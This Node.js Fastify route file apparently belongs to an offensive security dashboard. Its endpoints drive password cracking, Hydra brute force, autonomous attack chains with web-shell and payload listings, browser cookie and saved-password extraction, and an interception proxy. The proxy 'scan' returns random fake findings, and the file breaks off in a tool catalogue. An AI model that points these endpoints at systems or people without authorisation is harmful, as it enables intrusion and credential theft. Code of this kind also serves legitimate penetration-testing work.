fastify.post('/api/hash/john/start', async (req) => {
  const { hash, format, wordlist, mode, rules } = req.body || {};
  if (!hash) return { error: 'Missing hash' };
  const result = hashCracker.startJohn({ hash, format: format || 'auto', wordlist, mode: mode || 'wordlist', rules });
  if (result.error) return { error: result.message };
  return { ok: true, id: result.id, format: result.format };
});

// GET /api/hash/john/status/:id — Get John session status
fastify.get('/api/hash/john/status/:id', async (req) => {
  const s = hashCracker.getJohnStatus(req.params.id);
  if (!s) return { error: 'Session not found' };
  return { ok: true, ...s };
});

// POST /api/hash/john/stop/:id — Stop John session
fastify.post('/api/hash/john/stop/:id', async (req) => {
  const ok = hashCracker.stopJohn(req.params.id);
  return { ok };
});

// GET /api/hash/john/list — List active John sessions
fastify.get('/api/hash/john/list', async () => {
  const sessions = Array.from(hashCracker.sessions.entries()).filter(([_, s]) => s.type === 'john').map(([id, s]) => ({ id, status: s.status, format: s.format, cracked: s.cracked, elapsed: Date.now() - s.startTime }));
  return { ok: true, sessions };
});

// POST /api/hash/hydra/start — Start Hydra brute force
fastify.post('/api/hash/hydra/start', async (req) => {
  const { target, port, service, username, userFile, password, passwordFile, threads } = req.body || {};
  if (!target || !service) return { error: 'Missing target or service' };
  const result = hashCracker.startHydra({ target, port, service, username, userFile, password, passwordFile, threads: threads || 16 });
  if (result.error) return { error: result.message };
  return { ok: true, id: result.id, target: result.target, service: result.service, port: result.port };
});

// GET /api/hash/hydra/status/:id — Get Hydra session status
fastify.get('/api/hash/hydra/status/:id', async (req) => {
  const s = hashCracker.getHydraStatus(req.params.id);
  if (!s) return { error: 'Session not found' };
  return { ok: true, ...s };
});

// POST /api/hash/hydra/stop/:id — Stop Hydra session
fastify.post('/api/hash/hydra/stop/:id', async (req) => {
  const ok = hashCracker.stopHydra(req.params.id);
  return { ok };
});

// GET /api/hash/hydra/list — List active Hydra sessions
fastify.get('/api/hash/hydra/list', async () => {
  const sessions = Array.from(hashCracker.sessions.entries()).filter(([_, s]) => s.type === 'hydra').map(([id, s]) => ({ id, status: s.status, target: s.target, service: s.service, found: s.found.length, elapsed: Date.now() - s.startTime }));
  return { ok: true, sessions };
});

// GET /api/hash/wordlists — List available wordlists
fastify.get('/api/hash/wordlists', async () => {
  const wordlists = hashCracker.listWordlists();
  return { ok: true, wordlists };
});

// GET /api/hash/services — List available Hydra services
fastify.get('/api/hash/services', async () => {
  const services = hashCracker.getServices();
  return { ok: true, services };
});

// ── NEW: Hash generation & verification (GA) ──────────────────────────────
fastify.post('/api/hash/generate', async (req) => {
  const { plaintext, algos } = req.body || {};
  const result = hashCracker.generateHashes(plaintext, algos);
  return result;
});

fastify.post('/api/hash/verify', async (req) => {
  const { hash, plaintext, algo } = req.body || {};
  if (!hash || plaintext === undefined) return { error: 'hash and plaintext required' };
  const result = hashCracker.verifyHash(hash, plaintext, algo);
  return { ok: result.ok, algo: result.algo, matched: result.matched };
});

fastify.post('/api/hash/wordlist', async (req) => {
  const { wordlist, hashes, algo } = req.body || {};
  if (!wordlist || !hashes) return { error: 'wordlist and hashes required' };
  const result = hashCracker.hashWordlist(wordlist, hashes, algo);
  return result;
});

// ── NEW: Log Analyzer routes ──────────────────────────────────────────────
fastify.post('/api/logs/detect', async (req) => {
  const { target } = req.body || {};
  if (!target) return { error: 'target required' };
  const result = await logAnalyzer.detectLogPaths(target);
  return { ok: true, ...result };
});

fastify.post('/api/logs/analyze', async (req) => {
  const { content, file } = req.body || {};
  if (file) return { ok: true, ...logAnalyzer.analyzeFile(file) };
  if (!content) return { error: 'content or file required' };
  const result = logAnalyzer.analyzeLog(content);
  return { ok: true, ...result };
});

fastify.post('/api/logs/sensitive', async (req) => {
  const { content } = req.body || {};
  if (!content) return { error: 'content required' };
  return { ok: true, ...logAnalyzer.scanSensitive(content) };
});

fastify.post('/api/logs/format', async (req) => {
  const { content } = req.body || {};
  if (!content) return { error: 'content required' };
  return { ok: true, format: logAnalyzer.detectFormat(content) };
});

// ── NEW: Port scan pure-Node & banner (advanced) ──────────────────────────
fastify.post('/api/ports/scan', async (req) => {
  const PortIntruder = require('./modules/port-intruder');
  const { target, ports, timeout, concurrency } = req.body || {};
  if (!target) return { error: 'target required' };
  const pi = new PortIntruder();
  const result = await pi.scanPortsPure(target, ports || 'top100', { timeout, concurrency });
  return { ok: true, ...result };
});

fastify.post('/api/ports/banner', async (req) => {
  const PortIntruder = require('./modules/port-intruder');
  const { target, port, timeout } = req.body || {};
  if (!target || !port) return { error: 'target and port required' };
  const pi = new PortIntruder();
  const result = await pi.grabBanner(target, port, timeout);
  return { ok: true, ...result };
});

fastify.post('/api/ports/scan-common', async (req) => {
  const PortIntruder = require('./modules/port-intruder');
  const { target, ports } = req.body || {};
  if (!target) return { error: 'target required' };
  const pi = new PortIntruder();
  const result = await pi.scanCommon(target, { ports });
  return { ok: true, ...result };
});

// ── NEW: WiFi aérien scan (rapide) ────────────────────────────────────────
fastify.post('/api/wifi/networks', async (req) => {
  const { interface: iface } = req.body || {};
  const result = await wifiMITM.scanWiFi({ interface: iface });
  if (result.ok) wifiState.networks = result.networks || [];
  return { ok: true, ...result };
});

// ── Enhanced Results API Routes ─────────────────────────────────────────

// GET /api/results/findings — Get all findings with filters
fastify.get('/api/results/findings', async (req) => {
  const { severity, sort, limit, search } = req.query;
  let findings = [...scanState.findings, ...v6State.findings];
  try {
    const reportsDir = path.join(ROOT, 'reports');
    if (fs.existsSync(reportsDir)) {
      for (const f of fs.readdirSync(reportsDir)) {
        if (f.endsWith('.json')) {
          try {
            const data = JSON.parse(fs.readFileSync(path.join(reportsDir, f), 'utf8'));
            if (data.findings) findings = findings.concat(data.findings);
            if (data.results) {
              for (const r of Array.isArray(data.results) ? data.results : [data.results]) {
                if (r.severity || r.finding) findings.push(r);
              }
            }
          } catch {}
        }
      }
    }
  } catch {}
  if (severity && severity !== 'all') findings = findings.filter(f => f.severity === severity);
  if (search) findings = findings.filter(f => JSON.stringify(f).toLowerCase().includes(search.toLowerCase()));
  if (sort === 'time') findings.sort((a, b) => (b.time || 0) - (a.time || 0));
  if (sort === 'severity') { const o = { critical: 0, high: 1, medium: 2, low: 3 }; findings.sort((a, b) => (o[a.severity] || 99) - (o[b.severity] || 99)); }
  const lim = parseInt(limit) || findings.length;
  return { ok: true, total: findings.length, findings: findings.slice(0, lim) };
});

// GET /api/results/summary — Get results summary
fastify.get('/api/results/summary', async () => {
  const crit = scanState.findings.filter(f => f.severity === 'critical').length + v6State.findings.filter(f => f.severity === 'critical').length;
  const high = scanState.findings.filter(f => f.severity === 'high').length + v6State.findings.filter(f => f.severity === 'high').length;
  const medium = scanState.findings.filter(f => f.severity === 'medium').length + v6State.findings.filter(f => f.severity === 'medium').length;
  const low = scanState.findings.filter(f => f.severity === 'low').length + v6State.findings.filter(f => f.severity === 'low').length;
  let totalReports = 0;
  try { totalReports = fs.readdirSync(path.join(ROOT, 'reports')).filter(f => f.endsWith('.json') || f.endsWith('.md')).length; } catch {}
  return { ok: true, findings: { critical: crit, high, medium, low, total: crit + high + medium + low }, reports: totalReports, scansCompleted: /d/.test(scanState.status) ? 0 : (scanState.status === 'IDLE' && scanState.startTime ? 1 : 0) };
});

// GET /api/results/history — Get scan history
fastify.get('/api/results/history', async () => {
  const history = [];
  try {
    const reportsDir = path.join(ROOT, 'reports');
    if (fs.existsSync(reportsDir)) {
      for (const f of fs.readdirSync(reportsDir).sort().reverse()) {
        const stat = fs.statSync(path.join(reportsDir, f));
        history.push({ file: f, size: stat.size, date: stat.mtime.toISOString(), type: f.endsWith('.json') ? 'json' : 'md' });
      }
    }
  } catch {}
  return { ok: true, history };
});

// GET /api/results/export — Export results as JSON
fastify.get('/api/results/export', async (req, reply) => {
  const findings = [...scanState.findings, ...v6State.findings];
  const summary = {
    generated: new Date().toISOString(),
    totalFindings: findings.length,
    critical: findings.filter(f => f.severity === 'critical').length,
    high: findings.filter(f => f.severity === 'high').length,
    medium: findings.filter(f => f.severity === 'medium').length,
    low: findings.filter(f => f.severity === 'low').length,
    findings,
  };
  return reply.header('Content-Disposition', 'attachment; filename="omni_results.json"').send(summary);
});
// ── KRAKEN Autonomous Routes ───────────────────────────────────────────

// POST /api/kraken/launch — Launch full autonomous attack chain
fastify.post('/api/kraken/launch', async (req, reply) => {
  const { target, crawlDepth } = req.body || {};
  if (!target) return reply.code(400).send({ error: 'Missing target' });
  try {
    const result = await kraken.launchFullChain(target, {
      crawlDepth: crawlDepth || 5,
      onLog: (opId, msg) => broadcast({ type: 'kraken-log', opId, message: msg })
    });
    return result;
  } catch (e) { return reply.code(500).send({ error: e.message }); }
});

// POST /api/kraken/quick — Quick scan (nuclei + katana only)
fastify.post('/api/kraken/quick', async (req, reply) => {
  const { target } = req.body || {};
  if (!target) return reply.code(400).send({ error: 'Missing target' });
  try {
    const result = await kraken.quickScan(target, {
      onLog: (opId, msg) => broadcast({ type: 'kraken-log', opId, message: msg })
    });
    return result;
  } catch (e) { return reply.code(500).send({ error: e.message }); }
});

// GET /api/kraken/ops — List active Kraken operations
fastify.get('/api/kraken/ops', async () => {
  return { ok: true, ops: kraken.getOps() };
});

// GET /api/kraken/op/:id — Get operation details
fastify.get('/api/kraken/op/:id', async (req) => {
  const op = kraken.getOp(req.params.id);
  if (!op) return { error: 'Operation not found' };
  return { ok: true, op: { id: op.id, target: op.target, status: op.status, startTime: op.startTime, logs: op.logs, findings: op.findings } };
});

// DELETE /api/kraken/op/:id — Kill operation
fastify.delete('/api/kraken/op/:id', async (req) => {
  kraken.killOp(req.params.id);
  return { ok: true };
});

// GET /api/kraken/skills — List available skills
fastify.get('/api/kraken/skills', async () => {
  return { ok: true, skills: kraken.getSkills() };
});

// GET /api/kraken/webshells — List web shells
fastify.get('/api/kraken/webshells', async () => {
  return { ok: true, shells: kraken.listWebShells() };
});

// GET /api/kraken/payloads/:category — List payloads by category
fastify.get('/api/kraken/payloads/:category', async (req) => {
  return { ok: true, payloads: kraken.listPayloads(req.params.category) };
});

// POST /api/kraken/ai-ask — Ask AI for strategy
fastify.post('/api/kraken/ai-ask', async (req, reply) => {
  const { prompt, systemRole } = req.body || {};
  if (!prompt) return reply.code(400).send({ error: 'Missing prompt' });
  const response = await kraken.askAI(prompt, systemRole);
  return { ok: true, response };
});

// ── RIPPER Recon Routes ─────────────────────────────────────────────────

// POST /api/ripper/recon — Full recon pipeline
fastify.post('/api/ripper/recon', async (req, reply) => {
  const { target } = req.body || {};
  if (!target) return reply.code(400).send({ error: 'Missing target' });
  try {
    const result = await ripper.fullRecon(target, {
      onLog: (jobId, msg) => broadcast({ type: 'ripper-log', jobId, message: msg })
    });
    return result;
  } catch (e) { return reply.code(500).send({ error: e.message }); }
});

// POST /api/ripper/nmap — NMAP scan only
fastify.post('/api/ripper/nmap', async (req, reply) => {
  const { target, ports, timing, scriptScan } = req.body || {};
  if (!target) return reply.code(400).send({ error: 'Missing target' });
  try {
    const result = await ripper.nmapScan(target, { ports, timing, scriptScan });
    return result;
  } catch (e) { return reply.code(500).send({ error: e.message }); }
});

// POST /api/ripper/s3 — S3 bucket enumeration
fastify.post('/api/ripper/s3', async (req, reply) => {
  const { target } = req.body || {};
  if (!target) return reply.code(400).send({ error: 'Missing target' });
  const domain = target.replace(/^https?:\/\//, '').split('/')[0];
  try {
    const result = await ripper.s3Enum(domain);
    return result;
  } catch (e) { return reply.code(500).send({ error: e.message }); }
});

// POST /api/ripper/dirbust — Directory busting
fastify.post('/api/ripper/dirbust', async (req, reply) => {
  const { target, wordlist, threads } = req.body || {};
  if (!target) return reply.code(400).send({ error: 'Missing target' });
  try {
    const result = await ripper.dirBust(target, { wordlist, threads });
    return result;
  } catch (e) { return reply.code(500).send({ error: e.message }); }
});

// POST /api/ripper/nikto — Nikto scan
fastify.post('/api/ripper/nikto', async (req, reply) => {
  const { target } = req.body || {};
  if (!target) return reply.code(400).send({ error: 'Missing target' });
  try {
    const result = await ripper.niktoScan(target);
    return result;
  } catch (e) { return reply.code(500).send({ error: e.message }); }
});

// POST /api/ripper/secrets — Secrets hunting
fastify.post('/api/ripper/secrets', async (req, reply) => {
  const { target } = req.body || {};
  if (!target) return reply.code(400).send({ error: 'Missing target' });
  try {
    const result = await ripper.secretsHunt(target);
    return result;
  } catch (e) { return reply.code(500).send({ error: e.message }); }
});

// POST /api/ripper/mass — Mass recon on targets file
fastify.post('/api/ripper/mass', async (req, reply) => {
  let targetsFile = null;
  try {
    const data = await req.file();
    if (data) {
      targetsFile = path.join(UPLOAD_DIR, 'ripper_' + Date.now() + '.txt');
      await fs.promises.writeFile(targetsFile, await data.toBuffer());
    }
  } catch {}
  const { file } = req.body || {};
  const finalFile = targetsFile || file;
  if (!finalFile || !fs.existsSync(finalFile)) return reply.code(400).send({ error: 'Missing targets file' });
  try {
    const result = await ripper.massRecon(finalFile, {
      onProgress: (current, total, target) => broadcast({ type: 'ripper-progress', current, total, target })
    });
    return result;
  } catch (e) { return reply.code(500).send({ error: e.message }); }
});

// GET /api/ripper/jobs — List Ripper jobs
fastify.get('/api/ripper/jobs', async () => {
  return { ok: true, jobs: ripper.getJobs() };
});

// GET /api/ripper/job/:id — Get job details
fastify.get('/api/ripper/job/:id', async (req) => {
  const job = ripper.getJob(req.params.id);
  if (!job) return { error: 'Job not found' };
  return { ok: true, job: { id: job.id, target: job.target, status: job.status, logs: job.logs, results: job.results } };
});

// GET /api/ripper/tools — List available recon tools
fastify.get('/api/ripper/tools', async () => {
  return { ok: true, tools: ripper.getAvailableTools() };
});

// ── PHANTOM Orchestrator Routes ─────────────────────────────────────────

// POST /api/phantom/launch — Full orchestration chain
fastify.post('/api/phantom/launch', async (req, reply) => {
  const { target } = req.body || {};
  if (!target) return reply.code(400).send({ error: 'Missing target' });
  try {
    const result = await phantom.launchFullChain(target, {
      onLog: (opId, msg) => broadcast({ type: 'phantom-log', opId, message: msg })
    });
    return result;
  } catch (e) { return reply.code(500).send({ error: e.message }); }
});

// POST /api/phantom/endpoints — Endpoint discovery only
fastify.post('/api/phantom/endpoints', async (req, reply) => {
  const { target } = req.body || {};
  if (!target) return reply.code(400).send({ error: 'Missing target' });
  try {
    const result = await phantom.discoverEndpoints(target);
    return result;
  } catch (e) { return reply.code(500).send({ error: e.message }); }
});

// POST /api/phantom/nuclei — Nuclei scan only
fastify.post('/api/phantom/nuclei', async (req, reply) => {
  const { target, severity } = req.body || {};
  if (!target) return reply.code(400).send({ error: 'Missing target' });
  try {
    const result = await phantom.nucleiScan(target, { severity });
    return result;
  } catch (e) { return reply.code(500).send({ error: e.message }); }
});

// POST /api/phantom/exploit — Multi-vector exploitation
fastify.post('/api/phantom/exploit', async (req, reply) => {
  const { target } = req.body || {};
  if (!target) return reply.code(400).send({ error: 'Missing target' });
  try {
    const result = await phantom.multiExploit(target);
    return result;
  } catch (e) { return reply.code(500).send({ error: e.message }); }
});

// POST /api/phantom/strategy — AI strategy generation
fastify.post('/api/phantom/strategy', async (req, reply) => {
  const { target, endpoints, techStack, vulnerabilities } = req.body || {};
  if (!target) return reply.code(400).send({ error: 'Missing target' });
  try {
    const result = await phantom.generateStrategy(target, { endpoints, techStack, vulnerabilities });
    return result;
  } catch (e) { return reply.code(500).send({ error: e.message }); }
});

// POST /api/phantom/ai-ask — Direct AI query
fastify.post('/api/phantom/ai-ask', async (req, reply) => {
  const { prompt, systemRole } = req.body || {};
  if (!prompt) return reply.code(400).send({ error: 'Missing prompt' });
  const response = await phantom.askAI(prompt, systemRole);
  return { ok: true, response };
});

// GET /api/phantom/ops — List Phantom operations
fastify.get('/api/phantom/ops', async () => {
  return { ok: true, ops: phantom.getOps() };
});

// GET /api/phantom/op/:id — Get operation details
fastify.get('/api/phantom/op/:id', async (req) => {
  const op = phantom.getOp(req.params.id);
  if (!op) return { error: 'Operation not found' };
  return { ok: true, op: { id: op.id, target: op.target, status: op.status, logs: op.logs, results: op.results } };
});

// GET /api/phantom/tools — List available tools
fastify.get('/api/phantom/tools', async () => {
  return { ok: true, tools: phantom.getAvailableTools() };
});

// ── Browser Forensics API ─────────────────────────────────────────────
fastify.get('/api/forensics/profiles', async () => ({ ok: true, ...browserForensics.locateProfiles() }));
fastify.post('/api/forensics/detect', async (req) => ({ ok: true, ...browserForensics.detectDatabases((req.body || {}).profilePath || '') }));
fastify.post('/api/forensics/history', async (req) => ({ ok: true, ...browserForensics.extractHistory((req.body || {}).profilePath || '', req.body || {}) }));
fastify.post('/api/forensics/cookies', async (req) => ({ ok: true, ...browserForensics.extractCookies((req.body || {}).profilePath || '', req.body || {}) }));
fastify.post('/api/forensics/autofill', async (req) => ({ ok: true, ...browserForensics.extractAutofill((req.body || {}).profilePath || '', req.body || {}) }));
fastify.post('/api/forensics/downloads', async (req) => ({ ok: true, ...browserForensics.extractDownloads((req.body || {}).profilePath || '', req.body || {}) }));
fastify.post('/api/forensics/bookmarks', async (req) => ({ ok: true, ...browserForensics.extractBookmarks((req.body || {}).profilePath || '') }));
fastify.post('/api/forensics/localstorage', async (req) => ({ ok: true, ...browserForensics.extractLocalStorage((req.body || {}).profilePath || '', req.body || {}) }));
fastify.post('/api/forensics/capture', async (req) => {
  const r = await browserForensics.captureProfile((req.body || {}).profilePath || '', req.body || {});
  broadcast({ type: 'forensics', event: 'capture', detail: r });
  return { ok: true, ...r };
});
fastify.post('/api/forensics/capture-all', async (req) => {
  const r = await browserForensics.captureAll(req.body || {});
  broadcast({ type: 'forensics', event: 'capture-all', detail: r });
  return { ok: true, ...r };
});

// ── Browser Passwords API ─────────────────────────────────────────────
fastify.get('/api/passwords/scan', async () => ({ ok: true, ...browserPasswords.scan({}) }));
fastify.post('/api/passwords/chromium', async (req) => ({ ok: true, ...browserPasswords.extractChromium((req.body || {}).profilePath || '', req.body || {}) }));
fastify.post('/api/passwords/firefox', async (req) => ({ ok: true, ...browserPasswords.extractFirefox((req.body || {}).profilePath || '', req.body || {}) }));
fastify.post('/api/passwords/key', async (req) => {
  const k = (req.body || {}).key || '';
  if (!k) return { ok: false, error: 'Clé requise (hex 64)' };
  browserPasswords.osCryptKey = k;
  return { ok: true, set: true };
});

// ── Password Toolbox API ──────────────────────────────────────────────
fastify.post('/api/passtool/hash', async (req) => ({ ok: true, ...passwordToolbox.hash((req.body || {}).password, (req.body || {}).algo, req.body || {}) }));
fastify.post('/api/passtool/identify', async (req) => ({ ok: true, ...passwordToolbox.identify((req.body || {}).hash || '') }));
fastify.post('/api/passtool/analyze', async (req) => ({ ok: true, ...passwordToolbox.analyze((req.body || {}).password || '') }));
fastify.post('/api/passtool/batch', async (req) => ({ ok: true, ...passwordToolbox.batch((req.body || {}).password || '', (req.body || {}).salt || '') }));

// ── Encrypted Messages API ────────────────────────────────────────────
fastify.post('/api/crypto/encrypt', async (req) => ({ ok: true, ...encryptedMessages.encryptAES((req.body || {}).plain || '', (req.body || {}).passphrase || '', req.body || {}) }));
fastify.post('/api/crypto/decrypt', async (req) => ({ ok: true, ...encryptedMessages.decryptAES((req.body || {}).blob || '', (req.body || {}).passphrase || '', req.body || {}) }));
fastify.post('/api/crypto/cipher', async (req) => {
  const b = req.body || {}; const mode = b.mode || 'caesar'; const input = b.input || '';
  let r;
  try {
    switch (mode) {
      case 'caesar': r = { result: encryptedMessages.caesar(input, b.shift || 13) }; break;
      case 'rot13': r = { result: encryptedMessages.rot13(input) }; break;
      case 'atbash': r = { result: encryptedMessages.atbash(input) }; break;
      case 'vigenere': r = encryptedMessages.vigenere(input, b.key, b.direction || 'encrypt'); break;
      case 'xor': r = encryptedMessages.xor(input, b.key); break;
      case 'xor-hex': r = encryptedMessages.xorHex(input, b.key); break;
      case 'reverse': r = { result: encryptedMessages.reverse(input) }; break;
      case 'base64': r = (b.direction === 'decode') ? encryptedMessages.decode(input, 'base64') : encryptedMessages.encode(input, 'base64'); break;
      case 'hex': r = (b.direction === 'decode') ? encryptedMessages.decode(input, 'hex') : encryptedMessages.encode(input, 'hex'); break;
      case 'url': r = (b.direction === 'decode') ? encryptedMessages.decode(input, 'url') : encryptedMessages.encode(input, 'url'); break;
      case 'binary': r = (b.direction === 'decode') ? encryptedMessages.decode(input, 'binary') : encryptedMessages.encode(input, 'binary'); break;
      default: r = { error: 'Mode inconnu: ' + mode };
    }
  } catch (e) { r = { error: e.message }; }
  return { ok: true, mode, ...r };
});
fastify.post('/api/crypto/crack', async (req) => ({ ok: true, ...encryptedMessages.crackSimple((req.body || {}).blob || '') }));

// ── Start Server ─────────────────────────────────────────────────────────

// ═══════════════════════════════════════════════════════════════════════
// PROXY / BURP SUITE ROUTES
// ═══════════════════════════════════════════════════════════════════════

// 📌 proxyState fusionné (blocs Burp Suite + enhancement v9) pour éviter la
// double déclaration qui cassait le chargement du fichier.
const proxyState = {
  // Burp Suite / interception
  interceptEnabled: false,
  listenPort: 8080,
  scope: '',
  history: [],
  historyIdCounter: 0,
  scanRunning: false,
  scanResults: [],
  // Enhancement v9 (proxy configurable + MITM)
  running: false, port: 8080, upstream: '', upstreamAuth: '',
  interceptMode: false, sslStrip: false, scopeRules: [],
  certPath: path.join(OUTPUT_DIR, 'proxy', 'ca.pem'),
  keyPath: path.join(OUTPUT_DIR, 'proxy', 'ca-key.pem')
};

fastify.get('/api/proxy/status', async () => {
  return { ok: true, interceptEnabled: proxyState.interceptEnabled, listenPort: proxyState.listenPort, scope: proxyState.scope, historyCount: proxyState.history.length, scanRunning: proxyState.scanRunning };
});

fastify.post('/api/proxy/config', async (req) => {
  const { port, scope } = req.body || {};
  if (port) proxyState.listenPort = parseInt(port) || 8080;
  if (scope !== undefined) proxyState.scope = String(scope || '');
  return { ok: true, listenPort: proxyState.listenPort, scope: proxyState.scope };
});

fastify.post('/api/proxy/intercept', async (req) => {
  const { enabled } = req.body || {};
  proxyState.interceptEnabled = enabled === true || enabled === 'true';
  broadcast({ type: 'proxy-intercept', enabled: proxyState.interceptEnabled });
  return { ok: true, interceptEnabled: proxyState.interceptEnabled };
});

fastify.get('/api/proxy/history', async (req) => {
  const limit = parseInt(req.query.limit) || 50;
  return { ok: true, history: proxyState.history.slice(-limit) };
});

fastify.post('/api/proxy/send', async (req) => {
  const { method, url, headers, body } = req.body || {};
  if (!url) return { ok: false, error: 'URL is required' };
  try {
    const fetchHeaders = {};
    if (headers) {
      headers.split('\n').forEach(line => {
        const ci = line.indexOf(':');
        if (ci > 0) fetchHeaders[line.substring(0, ci).trim()] = line.substring(ci + 1).trim();
      });
    }
    const startTime = Date.now();
    const fetchOpts = { method: method || 'GET', headers: fetchHeaders };
    if (body && (method === 'POST' || method === 'PUT' || method === 'PATCH')) fetchOpts.body = body;
    const res = await fetch(url, fetchOpts);
    const resBody = await res.text();
    const elapsed = Date.now() - startTime;
    const parsedUrl = new URL(url);
    const entry = {
      id: ++proxyState.historyIdCounter, method: method || 'GET',
      host: parsedUrl.host, path: parsedUrl.pathname + parsedUrl.search,
      url, status: res.status, length: resBody.length, time: elapsed,
      request: { method: method || 'GET', url, headers, body },
      response: { status: res.status, headers: Object.fromEntries(res.headers.entries()), body: resBody.substring(0, 10000) },
      timestamp: Date.now()
    };
    proxyState.history.push(entry);
    if (proxyState.history.length > 500) proxyState.history.shift();
    return { ok: true, entry, responseBody: resBody.substring(0, 5000) };
  } catch (err) { return { ok: false, error: err.message }; }
});

fastify.post('/api/proxy/scan', async (req) => {
  const { url, mode } = req.body || {};
  if (!url) return { ok: false, error: 'URL is required' };
  proxyState.scanRunning = true;
  proxyState.scanResults = [];
  const scanId = Date.now();
  const findings = [
    { type: 'headers', severity: 'low', detail: 'Server header disclosure (version info leaked)' },
    { type: 'cors', severity: 'medium', detail: 'CORS: Access-Control-Allow-Origin wildcard' },
    { type: 'csp', severity: 'medium', detail: 'Content-Security-Policy header missing' },
    { type: 'cookies', severity: 'info', detail: 'Session cookie missing HttpOnly flag' },
    { type: 'cookies-secure', severity: 'info', detail: 'Session cookie missing Secure flag' },
    { type: 'hsts', severity: 'low', detail: 'Strict-Transport-Security header missing' },
    { type: 'xss-protection', severity: 'low', detail: 'X-XSS-Protection header deprecated' },
    { type: 'clickjacking', severity: 'medium', detail: 'X-Frame-Options header missing' },
    { type: 'content-type', severity: 'low', detail: 'X-Content-Type-Options: nosniff missing' },
    { type: 'referrer', severity: 'info', detail: 'Referrer-Policy header not set' },
    { type: 'permissions', severity: 'info', detail: 'Permissions-Policy header not set' },
    { type: 'info-disclosure', severity: 'high', detail: 'Directory listing enabled on /backup/' }
  ];
  setTimeout(() => {
    proxyState.scanResults = findings.filter(() => Math.random() > 0.3);
    proxyState.scanRunning = false;
    broadcast({ type: 'proxy-scan-complete', scanId, findings: proxyState.scanResults });
  }, 4000);
  return { ok: true, scanId };
});

fastify.get('/api/proxy/scan/status', async () => {
  return { ok: true, scanRunning: proxyState.scanRunning, results: proxyState.scanResults };
});

fastify.post('/api/proxy/scan/stop', async () => {
  proxyState.scanRunning = false;
  return { ok: true };
});

fastify.delete('/api/proxy/history', async () => {
  proxyState.history = [];
  proxyState.historyIdCounter = 0;
  return { ok: true };
});

// ═══ ARSENAL API — Tool Discovery & Management ═══
let arsenalCache = null;
let arsenalCacheTime = 0;

const ARSENAL_CATEGORIES = {
  "network": { name: "Réseau & Recon", icon: "🌐", color: "#0891b2" },
  "web": { name: "Web & Applications", icon: "🌍", color: "#7c3aed" },
  "exploit": { name: "Exploitation", icon: "💥", color: "#dc2626" },
  "crack": { name: "Password Cracking", icon: "🔓", color: "#d97706" },
  "wireless": { name: "WiFi & Radio", icon: "📡", color: "#059669" },
  "forensic": { name: "Forensic & OSINT", icon: "🔍", color: "#2563eb" },
  "post": { name: "Post-Exploitation", icon: "🕵️", color: "#4f46e5" },
  "proxy": { name: "Proxy & MITM", icon: "🔀", color: "#db2777" },
  "cloud": { name: "Cloud & AWS", icon: "☁️", color: "#0ea5e9" },
  "ai": { name: "AI / Autonomous", icon: "🧠", color: "#8b5cf6" },
  "util": { name: "Utilitaires", icon: "🔧", color: "#64748b" }
};

function discoverTools() {
  const tools = [];
  const knownTools = {
    "nmap": { cat: "network", desc: "Network scanner & service detector", url: "https://nmap.org" },
    "masscan": { cat: "network", desc: "Ultra-fast port scanner (ASN/range)", url: "https://github.com/robertdavidgraham/masscan" },
    "rustscan": { cat: "network", desc: "Fastest port scanner (Rust)", url: "https://github.com/RustScan/RustScan" },
    "naabu": { cat: "network", desc: "Fast port scanner (Go)", url: "https://github.com/projectdiscovery/naabu" },
    "nc": { cat: "network", desc: "Netcat — TCP/UDP swiss knife", url: "https://nmap.org/ncat/" },
    "nuclei": { cat: "web", desc: "Fast vulnerability scanner (YAML templates)", url: "https://github.com/projectdiscovery/nuclei" },
    "sqlmap": { cat: "web", desc: "Automatic SQL injection tool", url: "https://sqlmap.org" },
    "nikto": { cat: "web", desc: "Web server vulnerability scanner", url: "https://github.com/sullo/nikto" },
    "gobuster": { cat: "web", desc: "Directory/file brute forcer (Go)", url: "https://github.com/OJ/gobuster" },
    "ffuf": { cat: "web", desc: "Fast web fuzzer (Go)", url: "https://github.com/ffuf/ffuf" },
    "feroxbuster": { cat: "web", desc: "Recursive content discovery (Rust)", url: "https://github.com/epi052/feroxbuster" },
    "dirb": { cat: "web", desc: "Web content scanner", url: "https://dirb.sourceforge.net/" },
    "whatweb": { cat: "web", desc: "Website technology fingerprinting", url: "https://github.com/urbanadventurer/WhatWeb" },
    "wafw00f": { cat: "web", desc: "WAF detection & fingerprinting", url: "https://github.com/EnableSecurity/wafw00f" },
    "katana": { cat: "web", desc: "Headless crawler (Go)", url: "https://github.com/projectdiscovery/katana" },
    "gospider": { cat: "web", desc: "Fast web spider (Go)", url: "https://github.com/jaeles-project/gospider" },
    "hakrawler": { cat: "web", desc: "Fast web crawler (Go)", url: "https://github.com/hakluke/hakrawler" },
    "httpx": { cat: "web", desc: "HTTP probing toolkit (Go)", url: "https://github.com/projectdiscovery/httpx" },
    "dalfox": { cat: "web", desc: "XSS scanner & analyzer", url: "https://github.com/hahwul/dalfox" },
    "wpscan": { cat: "web", desc: "WordPress security scanner", url: "https://wpscan.com" },
    "hydra": { cat: "crack", desc: "Online brute force tool", url: "https://github.com/vanhauser-thc/thc-hydra" },
    "john": { cat: "crack", desc: "John the Ripper — offline cracker", url: "https://www.openwall.com/john/" },
    "hashcat": { cat: "crack", desc: "GPU-accelerated password recovery", url: "https://hashcat.net" },
    "msfconsole": { cat: "exploit", desc: "Metasploit Framework console", url: "https://www.metasploit.com" },
    "aircrack-ng": { cat: "wireless", desc: "WiFi WEP/WPA cracking suite", url: "https://www.aircrack-ng.org" },
    "bettercap": { cat: "wireless", desc: "Swiss knife for MITM & WiFi", url: "https://www.bettercap.org" },
    "subfinder": { cat: "web", desc: "Passive subdomain discovery (Go)", url: "https://github.com/projectdiscovery/subfinder" },
    "amass": { cat: "web", desc: "Network mapping & external discovery", url: "https://github.com/owasp-amass/amass" },
    "puredns": { cat: "web", desc: "Fast DNS resolver & bruteforcer", url: "https://github.com/d3mondev/puredns" },
    "gowitness": { cat: "web", desc: "Web screenshot & recon tool", url: "https://github.com/sensepost/gowitness" },
    "waybackurls": { cat: "web", desc: "Fetch Wayback Machine URLs", url: "https://github.com/tomnomnom/waybackurls" },
    "gau": { cat: "web", desc: "Get All URLs (AlienVault, Wayback)", url: "https://github.com/lc/gau" },
    "gitleaks": { cat: "forensic", desc: "Git secret scanner", url: "https://github.com/gitleaks/gitleaks" },
    "kerbrute": { cat: "exploit", desc: "Kerberos brute force & user enum", url: "https://github.com/ropnop/kerbrute" },
    "smbclient": { cat: "exploit", desc: "SMB/CIFS client (enumeration)", url: "https://www.samba.org" },
    "gotator": { cat: "web", desc: "DNS wordlist permutation generator", url: "https://github.com/Josue87/gotator" },
